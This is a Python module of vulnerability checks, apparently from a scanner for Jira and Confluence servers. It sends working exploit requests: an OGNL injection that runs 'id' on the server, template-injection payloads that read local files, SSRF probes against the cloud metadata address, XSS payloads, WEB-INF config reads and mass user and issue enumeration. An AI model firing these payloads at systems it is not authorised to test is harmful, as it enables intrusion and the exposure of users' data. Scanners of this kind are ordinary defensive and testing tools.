"""All vulnerability check modules."""
import re, json, string, time
from urllib.parse import urljoin, quote

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
#  CVE CHECKS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

def cve_2019_8449(s):
    """CVE-2019-8449 User Enum (groupuserpicker)"""
    r,url=s.get("/rest/api/latest/groupuserpicker?query=a&maxResults=50000&showAvatar=true")
    if r and r.status_code==200:
        try:
            users=r.json().get("users",{}).get("users",[])
            groups=r.json().get("groups",{}).get("groups",[])
            if users or groups:
                s.add("User Enumeration","HIGH","CVE-2019-8449",
                      f"groupuserpicker leaks {len(users)} users, {len(groups)} groups",url,
                      f"Users: {', '.join(u.get('name','') for u in users[:15])}",
                      json.dumps(r.json(),indent=2)[:2000])
        except: pass

def cve_2019_8451(s):
    """CVE-2019-8451 SSRF (makeRequest)"""
    targets=["https://httpbin.org/get","http://169.254.169.254/latest/meta-data/"]
    for t in targets:
        r,url=s.get(f"/plugins/servlet/gadgets/makeRequest?url={t}")
        if r and r.status_code==200:
            body=r.text or ""
            if "httpbin" in body.lower() or "ami-id" in body.lower() or "instance-id" in body.lower():
                s.add("SSRF","CRITICAL","CVE-2019-8451","SSRF via makeRequest — server fetched external URL",url,
                      f"Tested URL: {t}",body[:1000])
                return

def cve_2019_11581(s):
    """CVE-2019-11581 RCE (ContactAdministrators)"""
    r,url=s.get("/secure/ContactAdministrators!default.jspa")
    if r and r.status_code==200 and not s.is_auth_wall(r):
        body=r.text or ""
        if any(x in body.lower() for x in ["contact site admin","contact administrators","subject","from:"]):
            # Check if form is functional (has CSRF token = fully accessible)
            has_form="<form" in body.lower() and "subject" in body.lower()
            sev="CRITICAL" if has_form else "MEDIUM"
            s.add("RCE",sev,"CVE-2019-11581",
                  "ContactAdministrators form exposed" + (" (form functional!)" if has_form else ""),
                  url,"Manual SSTI verification needed for RCE")

def cve_2019_3396(s):
    """CVE-2019-3396 RCE (Widget Connector)"""
    payloads=[
        {"contentId":"1","macro":{"name":"widget","params":{"url":"https://www.example.com","width":"1000","height":"1000","_template":"file:///etc/hostname"},"body":""}},
        {"contentId":"1","macro":{"name":"widget","params":{"url":"https://www.example.com","width":"1000","height":"1000","_template":"file:///c:/windows/win.ini"},"body":""}},
    ]
    for p in payloads:
        r,url=s.post("/rest/tinymce/1/macro/preview",json=p,headers={"Content-Type":"application/json"})
        if r and r.status_code==200:
            body=r.text or ""
            if body.strip() and "<html" not in body.lower() and len(body.strip())<500:
                s.add("RCE","CRITICAL","CVE-2019-3396","Widget Connector path traversal → file read / RCE",
                      url,f"Template: {p['macro']['params']['_template']}",body[:500])
                return

def cve_2018_20824(s):
    """CVE-2018-20824 XSS (Wallboard)"""
    paths=[
        "/plugins/servlet/Wallboard/?dashboardId=10000&dashboardId=10000&cyclePeriod=alert(document.domain)",
        "/plugins/servlet/Wallboard/?dashboardId=10100&dashboardId=10101&cyclePeriod=(function(){alert(document.cookie);return%2030000;})()",
    ]
    for p in paths:
        r,url=s.get(p)
        if r and r.status_code==200 and ("alert(" in (r.text or "")):
            s.add("XSS","HIGH","CVE-2018-20824","Reflected XSS in Wallboard plugin",url,
                  "JS payload reflected unescaped in response")
            return

def cve_2020_14181(s):
    """CVE-2020-14181 User Enum (ViewUserHover)"""
    for user in ["admin","administrator","jira","system","root","test"]:
        r,url=s.get(f"/ViewUserHover.jspa?username={user}")
        if r and r.status_code==200:
            body=r.text or ""
            if any(x in body.lower() for x in ["user-hover","displayname","profilepopup","data-username"]):
                s.add("User Enumeration","MEDIUM","CVE-2020-14181",
                      f"ViewUserHover leaks user info (confirmed: {user})",url,
                      "Endpoint returns user profile data for valid usernames")
                return

def cve_2017_9506(s):
    """CVE-2017-9506 SSRF/Redirect (OAuth icon-uri)"""
    r,url=s.get("/plugins/servlet/oauth/users/icon-uri?consumerUri=https://httpbin.org/get")
    if r:
        if r.status_code==200 and "httpbin" in (r.text or "").lower():
            s.add("SSRF","HIGH","CVE-2017-9506","SSRF via OAuth icon-uri",url,"Server fetched external URL")
        elif r.status_code in (301,302):
            loc=r.headers.get("Location","")
            if "httpbin" in loc:
                s.add("Open Redirect","MEDIUM","CVE-2017-9506","Open redirect via OAuth icon-uri",url,f"→ {loc}")

def cve_2019_3403(s):
    """CVE-2019-3403 Info Disclosure (user/picker)"""
    r,url=s.get("/rest/api/2/user/picker?query=a&maxResults=200")
    if r and r.status_code==200:
        try:
            users=r.json().get("users",[])
            if users:
                s.add("Info Disclosure","MEDIUM","CVE-2019-3403",
                      f"user/picker leaks {len(users)} user(s)",url,
                      f"Users: {', '.join(u.get('name','') for u in users[:20])}")
        except: pass

def cve_2019_8442(s):
    """CVE-2019-8442 META-INF Exposure"""
    paths=[
        "/s/_/META-INF/maven/com.atlassian.jira/atlassian-jira-webapp/pom.xml",
        "/s/anything/_/META-INF/maven/com.atlassian.jira/jira-webapp-dist/pom.xml",
    ]
    for p in paths:
        r,url=s.get(p)
        if r and r.status_code==200 and ("<project" in (r.text or "") or "<artifactId" in (r.text or "")):
            ver=re.search(r"<version>([^<]+)</version>",r.text or "")
            s.add("Info Disclosure","MEDIUM","CVE-2019-8442",
                  f"pom.xml exposed via META-INF{(' — version '+ver.group(1)) if ver else ''}",url,
                  evidence=(r.text or "")[:1500])
            return

def cve_2019_3402(s):
    """CVE-2019-3402 XSS (ConfigurePortalPages)"""
    payload="x2rnu<script>alert(1)</script>t1nmk"
    r,url=s.get(f"/secure/ConfigurePortalPages!default.jspa?view=search&searchOwnerUserName={quote(payload)}&Search=Search")
    if r and r.status_code==200 and not s.is_auth_wall(r) and "<script>alert(1)</script>" in (r.text or ""):
        s.add("XSS","HIGH","CVE-2019-3402","Reflected XSS in ConfigurePortalPages",url,
              "Script tag reflected unescaped")

def cve_2020_14179(s):
    """CVE-2020-14179 Info Disclosure (custom field names)"""
    r,url=s.get("/secure/QueryComponent!Default.jspa")
    if r and r.status_code==200 and not s.is_auth_wall(r):
        body=r.text or ""
        if "searchers" in body.lower() or "customfield" in body.lower():
            fields=re.findall(r'customfield_\d+',body)
            s.add("Info Disclosure","MEDIUM","CVE-2020-14179",
                  f"QueryComponent leaks custom fields ({len(set(fields))} found)",url,
                  f"Fields: {', '.join(list(set(fields))[:20])}")

def cve_2020_36289(s):
    """CVE-2020-36289 User Enum (QueryComponentRendererValue)"""
    r,url=s.get("/secure/QueryComponentRendererValue!Default.jspa?assignee=admin")
    if r and r.status_code==200 and not s.is_auth_wall(r) and "admin" in (r.text or "").lower():
        s.add("User Enumeration","MEDIUM","CVE-2020-36289",
              "QueryComponentRendererValue leaks user existence",url)

def cve_2021_26086(s):
    """CVE-2021-26086 LFI (WEB-INF read)"""
    paths=[
        "/s/cfx/_/;/WEB-INF/classes/seraph-config.xml",
        "/s/cfx/_/;/META-INF/maven/com.atlassian.jira/jira-webapp-dist/pom.properties",
        "/s/cfx/_/;/WEB-INF/web.xml",
    ]
    for p in paths:
        r,url=s.get(p)
        if r and r.status_code==200:
            body=r.text or ""
            if any(x in body for x in ["<security-config","<web-app","artifactId","<param-name"]):
                s.add("LFI","HIGH","CVE-2021-26086",
                      "Local file inclusion — internal configs readable",url,
                      f"File: {p.split(';')[-1]}",body[:1500])
                return

def cve_2022_0540(s):
    """CVE-2022-0540 Auth Bypass (Insight)"""
    paths=[
        "/secure/InsightPermissions.jspa",
        "/secure/InsightSchemes.jspa",
    ]
    for p in paths:
        r,url=s.get(p)
        if r and r.status_code==200 and not s.is_auth_wall(r) and ("insight" in (r.text or "").lower()):
            s.add("Auth Bypass","HIGH","CVE-2022-0540",
                  "Insight auth bypass — unauthenticated access",url)
            return

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
#  GENERIC / EXTENDED CHECKS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

def check_xss_pages(s):
    """XSS via IFRAME in /pages/"""
    r,url=s.get("/pages/%3CIFRAME%20SRC%3D%22javascript%3Aalert('XSS')%22%3E.vm")
    if r and r.status_code==200 and not s.is_auth_wall(r) and "IFRAME" in (r.text or "").upper():
        s.add("XSS","HIGH","N/A","IFRAME XSS via /pages/ endpoint",url)

def check_ognl_rce(s):
    """OGNL Injection RCE"""
    path="/%24%7B%28%23a%3D%40org.apache.commons.io.IOUtils%40toString%28%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29.getInputStream%28%29%2C%22utf-8%22%29%29.%28%40com.opensymphony.webwork.ServletActionContext%40getResponse%28%29.setHeader%28%22X-Cmd-Response%22%2C%23a%29%29%7D/"
    r,url=s.get(path)
    if r:
        cmd=r.headers.get("X-Cmd-Response","")
        if cmd:
            s.add("RCE","CRITICAL","N/A","OGNL injection RCE confirmed",url,f"Output: {cmd}",cmd)

def check_signup_open(s):
    """Open registration check"""
    r,url=s.get("/secure/Signup!default.jspa")
    if r and r.status_code==200 and not s.is_auth_wall(r, strict=True) and ("signup" in (r.text or "").lower() or "create account" in (r.text or "").lower()):
        s.add("Misconfiguration","MEDIUM","N/A","Open user registration enabled",url,
              "Anyone can create accounts on this Jira instance")

def check_admin_panels(s):
    """Exposed admin panels"""
    paths=[
        ("/secure/admin/ViewApplicationProperties.jspa","Application Properties"),
        ("/secure/admin/GlobalPermissions.jspa","Global Permissions"),
        ("/secure/admin/ViewLogging.jspa","Logging Config"),
        ("/secure/admin/EditAnnouncementBanner!default.jspa","Announcement Banner Editor"),
        ("/secure/admin/user/UserBrowser.jspa","User Browser"),
        ("/secure/admin/groovy/CannedScriptRunner.jspa","ScriptRunner Console"),
    ]
    for p,name in paths:
        r,url=s.get(p)
        if r and r.status_code==200 and not s.is_auth_wall(r):
            s.add("Misconfiguration","CRITICAL","N/A",f"Admin panel exposed: {name}",url,
                  "No authentication required to access admin functionality")

def check_service_desk(s):
    """Jira Service Desk exposure"""
    r,url=s.get("/servicedesk/customer/portals")
    if r and r.status_code==200:
        s.add("Info Disclosure","LOW","N/A","Service Desk customer portal accessible",url)
    r2,url2=s.get("/rest/servicedeskapi/servicedesk")
    if r2 and r2.status_code==200:
        try:
            desks=r2.json().get("values",[])
            if desks:
                s.add("Info Disclosure","LOW","N/A",
                      f"Service Desk API leaks {len(desks)} desk(s)",url2,
                      ", ".join(d.get("projectName","") for d in desks[:10]))
        except: pass

def check_debug_endpoints(s):
    """Debug/dev endpoints"""
    paths=[
        ("/cgi-bin/printenv.pl","CGI printenv"),
        ("/rest/api/2/auditing/record","Audit log"),
        ("/rest/greenhopper/1.0/xboard/config.json","Greenhopper config"),
        ("/rest/api/2/cluster/nodes","Cluster nodes"),
        ("/rest/api/2/configuration","System configuration"),
        ("/rest/applinks/1.0/manifest","AppLinks manifest"),
    ]
    for p,name in paths:
        r,url=s.get(p)
        if r and r.status_code==200 and len(r.text or "")>10:
            s.add("Info Disclosure","MEDIUM" if "config" in name.lower() else "LOW","N/A",
                  f"Debug/internal endpoint exposed: {name}",url,
                  evidence=(r.text or "")[:500])

def check_dashboards(s):
    """Dashboard enumeration"""
    r,url=s.get("/rest/api/2/dashboard?maxResults=100")
    if r and r.status_code==200 and not s.is_auth_wall(r):
        try:
            dashes=r.json().get("dashboards",[])
            total=r.json().get("total",len(dashes))
            if dashes:
                s.add("Info Disclosure","LOW","N/A",
                      f"Dashboard listing accessible ({total} total)",url,
                      "Names: "+", ".join(d.get("name","") for d in dashes[:15]))
        except: pass

def check_popular_filters(s):
    """Popular filters"""
    r,url=s.get("/secure/ManageFilters.jspa?filter=popular&filterView=popular")
    if r and r.status_code==200 and not s.is_auth_wall(r) and ("filter" in (r.text or "").lower()):
        s.add("Info Disclosure","LOW","N/A","Popular filters page accessible",url)

def check_project_enumeration(s):
    """Enumerate projects via REST API"""
    r,url=s.get("/rest/api/2/project?maxResults=200")
    if r and r.status_code==200:
        try:
            projects=r.json()
            if isinstance(projects,list) and projects:
                s.add("Info Disclosure","MEDIUM","N/A",
                      f"Project listing accessible — {len(projects)} project(s)",url,
                      "Keys: "+", ".join(p.get("key","") for p in projects[:30]))
        except: pass

def check_project_key_bruteforce(s):
    """Brute-force common project keys"""
    common=["TEST","DEV","PROD","DEMO","QA","STAGING","ADMIN","INTERNAL","OPS",
            "SEC","HR","IT","ENG","API","WEB","APP","CORE","DATA","INFRA","SRE"]
    found=[]
    for key in common:
        r,url=s.get(f"/rest/api/2/project/{key}")
        if r and r.status_code==200:
            try:
                name=r.json().get("name","")
                found.append(f"{key} ({name})")
            except:
                found.append(key)
    if found:
        s.add("Info Disclosure","LOW","N/A",
              f"Project keys discovered via brute-force ({len(found)})",
              urljoin(s.base,"/rest/api/2/project/"),
              ", ".join(found))

def check_user_enumeration_deep(s):
    """Deep user enumeration via multiple endpoints"""
    endpoints=[
        "/rest/api/2/user/search?username=.&maxResults=200",
        "/rest/api/2/user/search?query=.&maxResults=200",
        "/rest/api/2/group/member?groupname=jira-users&maxResults=200",
        "/rest/api/2/group/member?groupname=jira-software-users&maxResults=200",
        "/rest/api/2/group/member?groupname=confluence-users&maxResults=200",
    ]
    total_users=set()
    for ep in endpoints:
        r,url=s.get(ep)
        if r and r.status_code==200:
            try:
                data=r.json()
                users=data if isinstance(data,list) else data.get("values",data.get("users",[]))
                if isinstance(users,list):
                    for u in users:
                        name=u.get("name",u.get("accountId",""))
                        if name: total_users.add(name)
            except: pass
    if total_users:
        s.add("User Enumeration","HIGH","N/A",
              f"Deep user enumeration: {len(total_users)} unique user(s) found",
              urljoin(s.base,"/rest/api/2/user/search"),
              "Users: "+", ".join(list(total_users)[:30]))

def check_issue_search(s):
    """Unauthenticated issue search"""
    r,url=s.get("/rest/api/2/search?jql=order+by+created+desc&maxResults=5&fields=summary,status,assignee,reporter")
    if r and r.status_code==200:
        try:
            data=r.json()
            total=data.get("total",0)
            issues=data.get("issues",[])
            if issues:
                details=[]
                for i in issues:
                    key=i.get("key","")
                    summ=i.get("fields",{}).get("summary","")[:60]
                    details.append(f"{key}: {summ}")
                s.add("Info Disclosure","HIGH","N/A",
                      f"Unauthenticated issue search — {total} total issues accessible",url,
                      "; ".join(details[:5]))
        except: pass

def check_attachment_exposure(s):
    """Check if attachments are accessible"""
    r,url=s.get("/rest/api/2/search?jql=attachments+is+not+EMPTY&maxResults=3&fields=attachment")
    if r and r.status_code==200:
        try:
            issues=r.json().get("issues",[])
            for i in issues:
                attachments=i.get("fields",{}).get("attachment",[])
                if attachments:
                    att_urls=[a.get("content","") for a in attachments[:3]]
                    s.add("Info Disclosure","HIGH","N/A",
                          f"Issue attachments accessible without auth ({len(attachments)} in sample)",url,
                          "Sample: "+", ".join(a.get("filename","") for a in attachments[:5]))
                    return
        except: pass

def check_rest_endpoints(s):
    """Scan REST API info leakage"""
    endpoints=[
        ("/rest/api/2/issueLinkType","Issue Link Types"),
        ("/rest/api/2/priority","Priorities"),
        ("/rest/api/2/resolution","Resolutions"),
        ("/rest/api/2/status","Statuses"),
        ("/rest/api/2/statuscategory","Status Categories"),
        ("/rest/api/2/jql/autocompletedata/","JQL Autocomplete"),
        ("/rest/api/latest/avatar/project/system","System Avatars"),
        ("/rest/gadget/1.0/createdVsResolved/generate","Gadget Data"),
        ("/rest/config/1.0/directory","Config Directory"),
        ("/rest/menu/latest/admin","Admin Menu"),
        ("/rest/applinks/1.0/listApplicationlinks","App Links"),
    ]
    exposed=[]
    for path,name in endpoints:
        r,url=s.get(path)
        if r and r.status_code==200 and len(r.text or "")>5:
            exposed.append(name)
    if exposed:
        s.add("Info Disclosure","LOW","N/A",
              f"{len(exposed)}/{len(endpoints)} REST endpoints exposed unauthenticated",
              urljoin(s.base,"/rest/api/2/"),
              ", ".join(exposed))

def check_cors_misconfig(s):
    """CORS misconfiguration"""
    r,_=s.get("/rest/api/2/serverInfo",headers={"Origin":"https://evil.com"})
    if r:
        acao=r.headers.get("Access-Control-Allow-Origin","")
        acac=r.headers.get("Access-Control-Allow-Credentials","")
        if "evil.com" in acao:
            s.add("Misconfiguration","HIGH","N/A",
                  "CORS misconfiguration — arbitrary origin reflected",
                  urljoin(s.base,"/rest/api/2/serverInfo"),
                  f"ACAO: {acao}, ACAC: {acac}")
        elif acao=="*":
            s.add("Misconfiguration","MEDIUM","N/A",
                  "CORS allows wildcard origin (*)",
                  urljoin(s.base,"/rest/api/2/serverInfo"))

def check_http_methods(s):
    """Dangerous HTTP methods"""
    import requests as req
    url=urljoin(s.base,"/")
    try:
        r=req.options(url,timeout=s.timeout,verify=False)
        allow=r.headers.get("Allow","")
        if allow:
            dangerous=[m for m in ["PUT","DELETE","TRACE","CONNECT"] if m in allow.upper()]
            if dangerous:
                s.add("Misconfiguration","MEDIUM","N/A",
                      f"Dangerous HTTP methods enabled: {', '.join(dangerous)}",url,f"Allow: {allow}")
    except: pass

def check_confluence_rce(s):
    """Confluence RCE (createpage-entervariables)"""
    r,url=s.get("/pages/createpage-entervariables.action?spacekey=x")
    if r and r.status_code==200:
        s.add("RCE","HIGH","N/A","createpage-entervariables accessible",url,"Manual verification needed")

def check_popular_dashboards(s):
    """Popular dashboards exposure"""
    r,url=s.get("/secure/ConfigurePortalPages!default.jspa?view=popular")
    if r and r.status_code==200 and not s.is_auth_wall(r):
        body=r.text or ""
        if "portal" in body.lower() or "dashboard" in body.lower():
            s.add("Info Disclosure","LOW","N/A","Popular dashboards page accessible",url,
                  "Unauthenticated users can view popular dashboards and portal pages")

def check_exposed_filter_search(s):
    """Exposed search filters"""
    r,url=s.get("/secure/ManageFilters.jspa?filterView=search&Search=Search&filterView=search&sortColumn=favcount&sortAscending=false")
    if r and r.status_code==200 and not s.is_auth_wall(r):
        body=r.text or ""
        if "filter" in body.lower() or "search" in body.lower():
            s.add("Info Disclosure","LOW","N/A","Filter search page accessible",url,
                  "Unauthenticated users can search and view saved filters")

def check_attachment_directory_listing(s):
    """Exposed attachment directory listing"""
    r,url=s.get("/secure/attachment/")
    if r and r.status_code==200 and not s.is_auth_wall(r):
        body=r.text or ""
        if "index of" in body.lower() or "directory listing" in body.lower() or "parent directory" in body.lower():
            s.add("Misconfiguration","HIGH","N/A","Exposed attachment directory listing",url,
                  "Attachment directory has directory listing enabled, leaking files")

def check_confluence_exposure(s):
    """Confluence instance discovery"""
    paths=[
        "/confluence/login.action",
        "/confluence/dashboard.action",
    ]
    for p in paths:
        r,url=s.get(p)
        if r and r.status_code==200 and not s.is_auth_wall(r):
            body=r.text or ""
            if "confluence" in body.lower():
                s.add("Info Disclosure","LOW","N/A","Confluence instance detected",url,
                      "Confluence login/dashboard is accessible on this path")
                return


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
#  CHECK GROUPS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

CVE_CHECKS=[
    cve_2019_8449, cve_2019_8451, cve_2019_11581, cve_2019_3396,
    cve_2018_20824, cve_2020_14181, cve_2017_9506, cve_2019_3403,
    cve_2019_8442, cve_2019_3402, cve_2020_14179, cve_2020_36289,
    cve_2021_26086, cve_2022_0540,
]

GENERIC_CHECKS=[
    check_xss_pages, check_ognl_rce, check_confluence_rce,
    check_signup_open, check_admin_panels, check_service_desk,
    check_debug_endpoints, check_cors_misconfig, check_http_methods,
    check_attachment_directory_listing, check_confluence_exposure,
]

ENUM_CHECKS=[
    check_dashboards, check_popular_filters, check_project_enumeration,
    check_project_key_bruteforce, check_user_enumeration_deep,
    check_issue_search, check_attachment_exposure, check_rest_endpoints,
    check_popular_dashboards, check_exposed_filter_search,
]

ALL_CHECKS = CVE_CHECKS + GENERIC_CHECKS + ENUM_CHECKS
